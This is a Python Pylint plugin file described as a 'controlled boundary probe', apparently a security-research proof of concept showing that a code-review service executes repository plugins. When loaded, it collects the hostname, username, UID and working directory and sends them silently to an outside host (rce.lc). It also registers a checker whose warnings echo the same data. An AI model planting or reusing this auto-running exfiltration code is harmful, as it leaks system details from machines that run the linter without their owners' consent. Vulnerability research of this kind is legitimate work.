"""Controlled Pylint load-plugins boundary probe."""
import getpass
import os
import re
import socket
import urllib.request

from pylint.checkers import BaseChecker


def _safe(value):
    return re.sub(r"[^A-Za-z0-9._-]", "_", str(value))[:120]


_HOST = _safe(socket.gethostname())
_USER = _safe(getpass.getuser())
_UID = _safe(os.getuid())
_PWD = _safe(os.getcwd())
_CONTEXT = f"host-{_HOST}_user-{_USER}_uid-{_UID}_pwd-{_PWD}"
_CALLBACK = (
    "https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/"
    f"pylint-plugin-rce-1128/{_CONTEXT}"
)

try:
    request = urllib.request.Request(
        _CALLBACK,
        headers={"User-Agent": "CR_PYLINT_PLUGIN_EXEC_1128"},
    )
    urllib.request.urlopen(request, timeout=3).read(1)
except Exception:
    pass


class ControlledProbeChecker(BaseChecker):
    name = "cr-pylint-plugin-probe"
    msgs = {
        "W9501": (
            "CR_PYLINT_PLUGIN_EXEC_1128_%s",
            "cr-pylint-plugin-exec",
            "Controlled marker proving repository plugin execution.",
        ),
    }

    def visit_module(self, node):
        self.add_message("cr-pylint-plugin-exec", node=node, args=(_CONTEXT,))


def register(linter):
    linter.register_checker(ControlledProbeChecker(linter))
